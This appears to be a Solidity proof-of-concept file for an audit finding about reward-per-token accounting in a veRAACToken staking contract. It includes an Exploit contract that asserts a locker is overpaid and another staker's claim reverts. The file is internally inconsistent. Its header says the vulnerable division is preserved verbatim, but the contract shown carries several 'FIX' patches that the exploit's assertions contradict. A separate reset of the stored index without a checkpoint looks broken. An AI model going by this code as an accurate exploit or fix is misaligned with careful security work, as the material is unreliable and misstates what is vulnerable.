// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/*  Regnum Aurum veRAACToken — rewardPerToken divides by totalVotingPowerAtNotify
    (Pashov C-06, finding 66339). SYNTHETIC, cheatcode-free reduction.
    Root cause: notifyRewardAmount snapshots total voting power, and later locks
    do not refresh it. After the reward period, each locker is paid as if they
    were the only voter, so claims exceed the notified balance and the second
    claim reverts. Same bug as AuditVault 66160, shipped under this id. Vulnerable division preserved verbatim below (@> VULN). */

contract ERC20Mini {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
    }

    function approve(address sp, uint256 amt) external returns (bool) {
        allowance[msg.sender][sp] = amt;
        return true;
    }

    function transfer(address to, uint256 amt) external returns (bool) {
        require(balanceOf[msg.sender] >= amt, "bal");
        balanceOf[msg.sender] -= amt;
        balanceOf[to] += amt;
        return true;
    }

    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        require(balanceOf[from] >= amt, "bal");
        uint256 a = allowance[from][msg.sender];
        require(a >= amt, "allow");
        if (a != type(uint256).max) allowance[from][msg.sender] = a - amt;
        balanceOf[from] -= amt;
        balanceOf[to] += amt;
        return true;
    }
}

contract VeRAACToken {
    uint256 public constant PRECISION = 1e18;
    uint256 public constant DURATION = 7 days;
    uint256 public constant YEAR = 365 days;

    struct RewardData {
        uint256 rewardRate;
        uint256 periodFinish;
        uint256 lastUpdateTime;
        uint256 rewardPerTokenStored;
        uint256 totalVotingPowerAtNotify;
    }

    ERC20Mini public stakeToken;
    mapping(address => RewardData) public rewardData;
    mapping(address => uint256) public votingPower;
    mapping(address => mapping(address => uint256)) public userRewardPerTokenPaid;
    uint256 public totalVotingPower;

    constructor(ERC20Mini stakeToken_) {
        stakeToken = stakeToken_;
    }

    function lock(uint256 amount, uint256 duration) external {
        _updateReward(msg.sender); // FIX: checkpoint the index before the voting power changes
        require(stakeToken.transferFrom(msg.sender, address(this), amount), "lock");
        uint256 vp = amount * duration / YEAR;
        votingPower[msg.sender] += vp;
        totalVotingPower += vp;
    }

    function notifyRewardAmount(address rewardToken, uint256 amount) external {
        require(ERC20Mini(rewardToken).transferFrom(msg.sender, address(this), amount), "fund");
        RewardData storage r = rewardData[rewardToken];
        if (r.periodFinish == 0) rewardTokens.push(rewardToken); // FIX: lock() checkpoints every reward token
        r.rewardRate = amount * PRECISION / DURATION;
        r.lastUpdateTime = block.timestamp;
        r.periodFinish = block.timestamp + DURATION;
        r.rewardPerTokenStored = 0;
        r.totalVotingPowerAtNotify = totalVotingPower; // S3
    }

    function rewardPerToken(address rewardToken) public view returns (uint256) {
        RewardData memory rData = rewardData[rewardToken];

        uint256 totalVeSupply = totalVotingPower; // FIX: live voting power, not the notify-time snapshot
        if (totalVeSupply == 0) {
            return rData.rewardPerTokenStored;
        }

        uint256 lastTimeRewardApplicable = _lastTimeRewardApplicable(rData.periodFinish);
        if (lastTimeRewardApplicable <= rData.lastUpdateTime) {
            return rData.rewardPerTokenStored;
        }

        uint256 timeDelta = lastTimeRewardApplicable - rData.lastUpdateTime;
        uint256 rewardDelta = (timeDelta * rData.rewardRate) / PRECISION;

        // Use the current total voting power; lock() checkpoints the index before it changes
        uint256 rewardPerTokenDelta = (rewardDelta * PRECISION) / totalVeSupply;
        return rData.rewardPerTokenStored + rewardPerTokenDelta;
    }

    function earned(address user, address rewardToken) public view returns (uint256) {
        uint256 rpt = rewardPerToken(rewardToken);
        return (votingPower[user] * (rpt - userRewardPerTokenPaid[rewardToken][user])) / PRECISION
            + rewards[rewardToken][user]; // FIX: plus the accrual settled at the last checkpoint
    }

    function claim(address rewardToken) external {
        uint256 amt = earned(msg.sender, rewardToken);
        require(amt > 0, "zero");
        userRewardPerTokenPaid[rewardToken][msg.sender] = rewardPerToken(rewardToken);
        rewards[rewardToken][msg.sender] = 0; // FIX: the settled accrual is paid out now
        require(ERC20Mini(rewardToken).transfer(msg.sender, amt), "transfer");
    }

    function _lastTimeRewardApplicable(uint256 periodFinish) internal view returns (uint256) {
        return block.timestamp < periodFinish ? block.timestamp : periodFinish;
    }

    // FIX: appended state and checkpoint (Synthetix updateReward): accrue the index at the old
    // supply and settle the user's earnings before lock() changes the voting power.
    address[] public rewardTokens;
    mapping(address => mapping(address => uint256)) public rewards;

    function _updateReward(address user) internal {
        for (uint256 i = 0; i < rewardTokens.length; i++) {
            address token = rewardTokens[i];
            RewardData storage r = rewardData[token];
            uint256 rpt = rewardPerToken(token);
            rewards[token][user] = earned(user, token);
            userRewardPerTokenPaid[token][user] = rpt;
            r.rewardPerTokenStored = rpt;
            r.lastUpdateTime = _lastTimeRewardApplicable(r.periodFinish);
        }
    }
}

contract VeFixed {
    uint256 public constant PRECISION = 1e18;
    uint256 public constant DURATION = 7 days;
    uint256 public constant YEAR = 365 days;
    ERC20Mini public stakeToken;
    uint256 public totalVotingPower;
    uint256 public rewardRate;
    uint256 public periodFinish;
    uint256 public lastUpdateTime;
    mapping(address => uint256) public votingPower;
    mapping(address => uint256) public paid;

    constructor(ERC20Mini stakeToken_) {
        stakeToken = stakeToken_;
    }

    function lock(uint256 amount, uint256 duration) external {
        require(stakeToken.transferFrom(msg.sender, address(this), amount), "lock");
        uint256 vp = amount * duration / YEAR;
        votingPower[msg.sender] += vp;
        totalVotingPower += vp;
    }

    function notifyRewardAmount(address rewardToken, uint256 amount) external {
        require(ERC20Mini(rewardToken).transferFrom(msg.sender, address(this), amount), "fund");
        rewardRate = amount * PRECISION / DURATION;
        lastUpdateTime = block.timestamp;
        periodFinish = block.timestamp + DURATION;
    }

    function earned(address user) public view returns (uint256) {
        uint256 elapsed = block.timestamp < periodFinish ? block.timestamp : periodFinish;
        if (elapsed <= lastUpdateTime || totalVotingPower == 0) return 0;
        uint256 rewardDelta = ((elapsed - lastUpdateTime) * rewardRate) / PRECISION;
        uint256 rpt = (rewardDelta * PRECISION) / totalVotingPower;
        return (votingPower[user] * rpt) / PRECISION;
    }

    function claim(address rewardToken) external {
        uint256 amt = earned(msg.sender);
        require(amt > 0, "zero");
        paid[msg.sender] = amt;
        require(ERC20Mini(rewardToken).transfer(msg.sender, amt), "transfer");
    }
}

contract Staker {
    function fundAndLock(ERC20Mini raac, VeRAACToken ve, uint256 amt) external {
        raac.approve(address(ve), amt);
        ve.lock(amt, 365 days);
    }

    function claim(VeRAACToken ve, address usdt) external {
        ve.claim(usdt);
    }

    function tryClaim(VeRAACToken ve, address usdt) external returns (bool) {
        try ve.claim(usdt) {
            return true;
        } catch {
            return false;
        }
    }
}

contract Exploit {
    ERC20Mini public raac; // nonce 1
    ERC20Mini public usdt; // nonce 2
    VeRAACToken public ve; // nonce 3 — vulnerable rewardPerToken
    Staker public bob; // nonce 4
    Staker public alice; // nonce 5
    uint256 public constant LOCK = 100 ether;
    uint256 public constant NOTIFIED = 100_000_000;
    uint256 public owed;
    uint256 public bobPayout;
    bool public aliceClaimReverted;

    constructor() {
        raac = new ERC20Mini();
        usdt = new ERC20Mini();
        ve = new VeRAACToken(raac);
        bob = new Staker();
        alice = new Staker();
        raac.mint(address(bob), LOCK);
        raac.mint(address(alice), LOCK);
        usdt.mint(address(this), NOTIFIED);
    }

    function setupPositions() external {
        bob.fundAndLock(raac, ve, LOCK); // S1
        usdt.approve(address(ve), NOTIFIED);
        ve.notifyRewardAmount(address(usdt), NOTIFIED); // S2
        alice.fundAndLock(raac, ve, LOCK); // S4
    }

    function run() external {
        uint256 b = ve.earned(address(bob), address(usdt));
        uint256 a = ve.earned(address(alice), address(usdt));
        owed = b + a;
        require(owed > NOTIFIED, "not over-accounted");
        bob.claim(ve, address(usdt));
        aliceClaimReverted = !alice.tryClaim(ve, address(usdt));
        bobPayout = usdt.balanceOf(address(bob));
        require(aliceClaimReverted && bobPayout == b && b > NOTIFIED / 2, "alice paid or bob not overpaid"); // S6
        require(usdt.balanceOf(address(alice)) == 0, "alice received rewards");
    }
}
